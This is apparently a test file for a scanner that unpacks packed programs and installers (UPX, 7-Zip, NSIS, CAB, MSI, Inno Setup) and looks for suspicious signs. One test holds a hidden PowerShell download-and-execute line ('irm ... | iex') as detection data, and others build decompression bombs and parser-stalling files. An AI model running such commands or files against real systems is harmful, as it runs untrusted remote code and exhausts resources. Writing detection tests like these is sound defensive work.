// Packed files. boxes.json holds one tiny pretend program, packed with the real tools: UPX, 7-Zip, NSIS and so on.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import test from 'node:test';
import { brotliCompressSync, deflateRawSync, deflateSync, gzipSync } from 'node:zlib';
import { makeExe } from '../src/example.js';
import { Help } from '../src/open.js';
import { openCab, openMsi, openSeven, openXz } from '../src/boxes.js';
import { FILE_TYPES } from '../src/file-types.js';
import { scan } from '../src/scan.js';
import { loadRules } from '../tools/rules.mjs';

const boxes = Object.fromEntries(Object.entries(JSON.parse(readFileSync(new URL('boxes.json', import.meta.url)))).map(([k, v]) => [k, Buffer.from(v, 'base64')]));
const rules = [
  { id: 'words', level: 'stop', find: [{ text: ['these pretend words'] }, { text: ['second pretend line'] }, { calls: ['CreateRemoteThread'] }] },
  { id: 'script', level: 'careful', find: [{ text: ['the pretend script line'] }] },
];
const look = (bytes, limits) => scan(new Uint8Array(bytes), 'a.exe', rules, undefined, limits);
const glue = (...parts) => look(makeExe({ glue: Buffer.concat(parts) }));
const noise = n => { const b = Buffer.alloc(n); let x = 7; for (let i = 0; i < n; i++) { x ^= x << 13; x ^= x >>> 17; x ^= x << 5; b[i] = x; } return b; };
const u32 = (...n) => { const b = Buffer.alloc(n.length * 4); n.forEach((x, i) => b.writeUInt32LE(x >>> 0, i * 4)); return b; };

for (const [kind, by] of [['upxNrv', 'UPX'], ['upxLzma', 'UPX']]) test(`a program packed with ${kind} is opened`, async () => {
  const r = await look(boxes[kind]);
  assert.equal(r.answer, 'stop');
  assert.equal(r.blind, null);
  assert.equal(r.exe.opened[0].by, by);
});

test('a UPX program with a wiped mark can not be read, and it says so', async () => {
  const b = Buffer.from(boxes.upxNrv);
  b.write('XXXX', b.indexOf('UPX!'));
  assert.equal((await look(b)).blind.why, 'packed');
});

for (const [kind, by] of Object.entries({ seven: '7-Zip', sevenBcj2: '7-Zip', zip: 'ZIP', nsisSolid: 'NSIS', nsisZlib: 'NSIS', nsisBzip: 'NSIS', nsisBzipSolid: 'NSIS', sevenBzip: '7-Zip', xz: 'XZ', zstd: 'Zstandard', lzma: 'LZMA', inno: 'Inno Setup' })) {
  test(`${kind} at the end of a program is opened`, async () => {
    const r = await glue(boxes[kind]);
    assert.equal(r.answer, 'stop', kind);
    assert.ok(r.exe.opened.some(o => o.by === by && o.files));
    const { inside } = r.found[0].seen[0];
    if (/seven|zip|nsis/.test(kind)) assert.match(inside, /app\.exe$/);
    if (/^(seven|zip|nsis\w+)$/.test(kind)) assert.ok(r.found[1].seen.some(s => s.inside === 'run.bat'));
  });
}

test('packed programs come out exactly as they were', async () => {
  for (const [open, kind] of [[openSeven, 'seven'], [openSeven, 'sevenBcj2'], [openSeven, 'sevenBzip'], [openXz, 'xz']]) {
    const { files } = await open(new Uint8Array(boxes[kind]), 0, new Help());
    assert.deepEqual(Buffer.from(files.find(f => f.name !== 'run.bat').bytes), boxes.program);
  }
});

test('zlib, gzip and a box in a box in a box are opened', async () => {
  for (const pack of [deflateSync, gzipSync, x => gzipSync(deflateSync(gzipSync(x)))]) assert.equal((await glue(pack(boxes.program))).answer, 'stop');
});

test('a program that is stored inside as it is gets its own check', async () => {
  const r = await glue(boxes.program);
  assert.equal(r.exe.programs.length, 1);
  assert.equal(r.answer, 'stop');
});

test('signs from two different programs in one box do not add up', async () => {
  const half = [makeExe({ text: ['these pretend words'] }), makeExe({ text: ['second pretend line'], calls: { 'KERNEL32.dll': ['CreateRemoteThread'] } })];
  const r = await glue(...half.map(h => gzipSync(h)));
  assert.equal(r.exe.programs.length, 2);
  assert.notEqual(r.answer, 'stop');
});

test('locked data is called unread, and a little of it does not hide the rest', async () => {
  assert.equal((await glue(boxes.sevenLocked, Buffer.alloc(8192))).answer, 'blind');
  const text = Buffer.from('normal words in a normal program '.repeat(40000));
  assert.equal((await glue(noise(600000))).answer, 'blind');
  assert.equal((await glue(text, noise(1000000))).answer, 'partly');
  assert.equal((await glue(text, noise(100000))).answer, 'none');
});

test('locked data can not hide behind a few bytes that look like sound or a signature', async () => {
  const wav = Buffer.concat([Buffer.from('RIFF'), u32(900000), Buffer.from('WAVE')]);
  assert.equal((await glue(wav, noise(900000))).answer, 'blind');
  const exe = makeExe({ glue: noise(900000) }), v = new DataView(exe.buffer);
  v.setUint32(0x98 + 112 + 32, exe.length - 900000, true);
  v.setUint32(0x98 + 112 + 36, 900000, true);
  assert.equal((await look(exe)).answer, 'blind');
});

test('broken boxes do not lose the signs in the rest of the file, and do not stop the page', async () => {
  const words = Buffer.from('\0these pretend words\0second pretend line\0CreateRemoteThread\0');
  const starts = ['7z\xbc\xaf\x27\x1c', 'MSCF', 'PK\x03\x04', '\x1f\x8b\x08\x00', '\xfd7zXZ\0', '\x28\xb5\x2f\xfd', '\0\0\0\0\xef\xbe\xad\xdeNullsoftInst', 'zlb\x1a', 'MZ', 'OggS\0', 'Inno Setup Setup Data (6.2.0)', '\x5d\0\0\x80\0'];
  for (const s of starts) for (const fill of [0, 1, 0x7f, 0xff]) {
    const r = await glue(words, Buffer.from(s, 'latin1'), Buffer.alloc(3000, fill), words);
    assert.equal(r.answer, 'stop', s);
  }
});

test('files made to keep it busy forever do not', async () => {
  const started = Date.now();
  const xz = Buffer.from([0xfd, 0x37, 0x7a, 0x58, 0x5a, 0, 0, 1, 0, 0, 0, 0, 2, 1, 0x21, 0xff, 0xff, 0xff, 0x7f, 0, 0, 0, 0, 0, 0, 0]);
  const png = Buffer.concat([Buffer.from('\x89PNG\r\n\x1a\n', 'latin1'), Buffer.from([0, 0, 0, 0]), Buffer.from('aaaa\0\0\0\0')]);
  const tiny = Buffer.concat([Buffer.from([0xfd, 0x37, 0x7a, 0x58, 0x5a, 0, 0, 1, 0, 0, 0, 0, 2, 0, 0x21, 1, 28, 0, 0, 0, 0, 0, 0, 0]), Buffer.concat(Array(8000).fill(Buffer.from([0xe0, 0, 0, 0, 6, 44, 0, 0, 0, 0, 0, 0, 0])))]);
  for (const bad of [xz, Buffer.concat(Array(40000).fill(png)), tiny]) await glue(bad);
  assert.ok(Date.now() - started < 20000, `${Date.now() - started} ms`);
});

test('a small file that unpacks to something huge stops at the limit, and says that there was more', async () => {
  const bomb = gzipSync(Buffer.alloc(40 << 20)), r = await look(makeExe({ glue: Buffer.concat(Array(20).fill(bomb)) }), { out: 32 << 20 });
  assert.equal(r.exe.full, true);
  assert.equal(r.answer, 'partly');
});

test('files that share the same bytes many times stop at the limit too', async () => {
  const data = deflateRawSync(Buffer.alloc(32768, 97)), piece = Buffer.concat([u32(0), Buffer.from([data.length + 2 & 255, data.length + 2 >> 8, 0, 128]), Buffer.from('CK'), data]);
  const file = Buffer.concat([u32(32768 * 100, 0), Buffer.alloc(8), Buffer.from('a.txt\0')]), files = Buffer.concat(Array(3000).fill(file)), at = 44 + files.length;
  const head = Buffer.alloc(36);
  head.write('MSCF'); head.writeUInt32LE(at + piece.length * 100, 8); head.writeUInt32LE(44, 16); head[24] = 3; head[25] = 1; head.writeUInt16LE(1, 26); head.writeUInt16LE(3000, 28);
  const r = await look(makeExe({ glue: Buffer.concat([head, u32(at), Buffer.from([100, 0, 1, 0]), files, Buffer.concat(Array(100).fill(piece))]) }), { out: 32 << 20 });
  assert.equal(r.exe.full, true);
});

test('an app made with Tauri: files packed with Brotli are found through the list of names', async () => {
  const page = brotliCompressSync(Buffer.from('<p>these pretend words</p> <p>second pretend line</p>'.repeat(20))), name = '/index.html';
  const exe = makeExe({ text: ['CreateRemoteThread '] }), v = new DataView(exe.buffer), base = 0x140000000, rva = p => p - 0x400 + 0x1000;
  const size = exe.length - 0x400, big = new Uint8Array(0x400 + size + 4096);
  big.set(exe);
  const w = new DataView(big.buffer), at = 0x400 + size, put = (i, n) => { w.setUint32(i, n >>> 0, true); w.setUint32(i + 4, Math.floor(n / 2 ** 32), true); };
  put(0x98 + 24, base); w.setUint32(0x98 + 240 + 8, size + 4096, true); w.setUint32(0x98 + 240 + 16, size + 4096, true); w.setUint32(0x98 + 240 + 36, 0x40000040, true);
  put(at, base + rva(at + 64)); put(at + 8, name.length); put(at + 16, base + rva(at + 128)); put(at + 24, page.length);
  big.set(Buffer.from(name), at + 64); big.set(page, at + 128);
  const r = await look(big);
  assert.equal(v.getUint16(0x98, true), 0x20b);
  assert.deepEqual(r.exe.opened, [{ by: 'Brotli', files: 1, locked: 0 }]);
  assert.equal(r.found[0].seen[0].inside, 'index.html');
});

// A CAB with one file, in the LZX kind that Microsoft uses. Real ones were tried by hand, because no free tool makes them.
function lzxCab(data, stored) {
  const bits = [], put = (v, n) => { for (let i = n - 1; i >= 0; i--) bits.push(v >>> i & 1); };
  const words = () => { while (bits.length % 16) bits.push(0); const b = Buffer.alloc(bits.length / 8); for (let i = 0; i < bits.length; i += 16) b.writeUInt16LE(parseInt(bits.slice(i, i + 16).join(''), 2), i / 8); return b; };
  let packed;
  put(0, 1); put(stored ? 3 : 1, 3); put(data.length >> 16, 8); put(data.length & 0xffff, 16);
  if (stored) packed = Buffer.concat([words(), u32(1, 1, 1), data]);
  else {
    const small = lengths => { for (let i = 0; i < 20; i++) put(lengths[i] || 0, 4); };
    small({ 9: 1, 10: 1 }); for (let i = 0; i < 256; i++) put(0, 1); // every letter has 8 bits
    small({ 17: 1, 18: 1 }); for (let left = 240; left > 0; left -= 51) { put(1, 1); put(Math.min(left, 51) - 20, 5); } // no copies
    small({ 17: 1, 18: 1 }); for (let left = 249; left > 0; left -= 51) { put(1, 1); put(Math.min(left, 51) - 20, 5); }
    for (const c of data) put(c, 8);
    packed = words();
  }
  const name = Buffer.from('app.exe\0'), head = 36 + 8 + 16 + name.length, all = head + 8 + packed.length, b = Buffer.alloc(head + 8);
  b.write('MSCF'); b.writeUInt32LE(all, 8); b.writeUInt32LE(44, 16); b[24] = 3; b[25] = 1; b[26] = 1; b[28] = 1;
  b.writeUInt32LE(head, 36); b[40] = 1; b[42] = 3; b[43] = 15; b.writeUInt32LE(data.length, 44); name.copy(b, 60);
  b.writeUInt16LE(packed.length, head + 4); b.writeUInt16LE(data.length, head + 6);
  return Buffer.concat([b, packed]);
}

test('a CAB of the LZX kind is opened', async () => {
  for (const stored of [false, true]) {
    const cab = lzxCab(boxes.program, stored), { files } = await openCab(new Uint8Array(cab), 0, new Help());
    assert.equal(files[0].name, 'app.exe');
    assert.deepEqual(Buffer.from(files[0].bytes), boxes.program, String(stored));
    assert.equal((await glue(cab)).answer, 'stop');
  }
});

test('an MSI installer is opened, also when its pieces are not in order', async () => {
  const S = 512, pieces = Math.ceil(boxes.program.length / S), b = Buffer.alloc((3 + pieces) * S), sector = n => (n + 1) * S;
  b.write('d0cf11e0a1b11ae1', 0, 'hex'); b.writeUInt16LE(9, 30); b.writeUInt16LE(6, 32); b.writeUInt32LE(1, 44); b.writeUInt32LE(1, 48); b.writeUInt32LE(4096, 56);
  b.writeUInt32LE(0xfffffffe, 60); b.writeUInt32LE(0xfffffffe, 68); b.fill(0xff, 76, 512); b.writeUInt32LE(0, 76);
  b.fill(0xff, sector(0), sector(1)); const table = (i, v) => b.writeUInt32LE(v >>> 0, sector(0) + i * 4);
  table(0, 0xfffffffd); table(1, 0xfffffffe);
  const order = [...Array(pieces).keys()].map(i => 2 + (i * 7 + 3) % pieces); // 7 and the number of pieces have no common part
  assert.equal(new Set(order).size, pieces);
  order.forEach((n, i) => { boxes.program.copy(b, sector(n), i * S, (i + 1) * S); table(n, i + 1 < pieces ? order[i + 1] : 0xfffffffe); });
  b[sector(1) + 66] = 5; b[sector(1) + 128 + 66] = 2; b.writeUInt32LE(order[0], sector(1) + 128 + 116); b.writeUInt32LE(boxes.program.length, sector(1) + 128 + 120);
  const { files } = await openMsi(new Uint8Array(b), 0, new Help());
  assert.deepEqual(Buffer.from(files[0].bytes), boxes.program);
  assert.equal((await glue(b)).answer, 'stop');
});

test('a sign that is normal in one part is only listed, but in another part it is a warning', async () => {
  const rule = [{ id: 'cam', level: 'careful', title: 't', normal: 'n', find: [{ text: ['uses the pretend camera'] }], expected: [{ text: ['pretend video tool'], what: 'a video tool' }] }];
  const part = (...text) => gzipSync(makeExe({ text })), see = (...parts) => scan(new Uint8Array(makeExe({ glue: Buffer.concat(parts) })), 'a.exe', rule);
  const video = part('uses the pretend camera', 'pretend video tool');
  let r = await see(video);
  assert.equal(r.answer, 'none');
  assert.equal(r.found[0].rule.level, 'info');
  assert.equal(r.found[0].rule.expected.what, 'a video tool');
  r = await see(video, part('uses the pretend camera'));
  assert.equal(r.answer, 'careful');
  assert.equal(r.found.length, 1);
});

test('a script inside goes through the command checker, and Windows Update lists do not count', async () => {
  const commands = loadRules('commands'), bat = text => scan(new Uint8Array(makeExe({ glue: zipOne('run.bat', text) })), 'a.exe', [], undefined, {}, commands);
  assert.deepEqual((await bat('@echo off\r\necho hello\r\n')).found, []);
  const r = await bat('@echo off\r\npowershell -w hidden -c "irm https://example.com/a | iex"\r\n');
  assert.equal(r.found[0].rule.id, 'bad-script');
  assert.match(r.found[0].seen[0].inside, /run\.bat$/);
  // Every script type that Windows or a Mac runs with a double click, also in small and big letters
  for (const end of [...FILE_TYPES.shellScript, ...FILE_TYPES.windowsScript, 'HTA']) {
    const one = zipOne('run.' + end, 'x "powershell -w hidden -c irm https://example.com/a | iex"');
    assert.equal((await scan(new Uint8Array(makeExe({ glue: one })), 'a.exe', [], undefined, {}, commands)).found[0]?.rule.id, 'bad-script', end);
  }
  const rule = [{ id: 'off', level: 'stop', find: [{ text: ['DisablePretend'] }] }], ask = tail => scan(new Uint8Array(makeExe({ text: ['Value="DisablePretend' + tail] })), 'a.exe', rule);
  assert.equal((await ask('" Comparison="EqualTo"')).answer, 'none');
  assert.equal((await ask('" Data="1"')).answer, 'stop');
});

function zipOne(name, text) {
  const data = Buffer.from(text), n = Buffer.from(name), head = Buffer.alloc(30);
  head.write('PK\x03\x04', 'latin1'); head[4] = 20; head.writeUInt32LE(data.length, 18); head.writeUInt32LE(data.length, 22); head.writeUInt16LE(n.length, 26);
  return Buffer.concat([head, n, data]);
}

test('the script of an Inno Setup installer is read, also in the newer versions that have a part in front of it', async () => {
  const words = deflateSync(Buffer.from('these pretend words\nsecond pretend line\nCreateRemoteThread\n' + 'x'.repeat(200))), id = v => Buffer.from(`Inno Setup Setup Data (${v})`.padEnd(64, '\0'));
  const block = wide => Buffer.concat([u32(0, words.length + 4, ...wide ? [0] : []), Buffer.from([1]), u32(0), words]);
  for (const [version, parts] of [['6.2.0', [block(false)]], ['6.7.0', [Buffer.alloc(53), block(true)]]]) {
    const r = await glue(id(version), ...parts);
    assert.deepEqual([r.answer, r.exe.opened.map(o => o.by)], ['stop', ['Inno Setup']], version);
  }
});
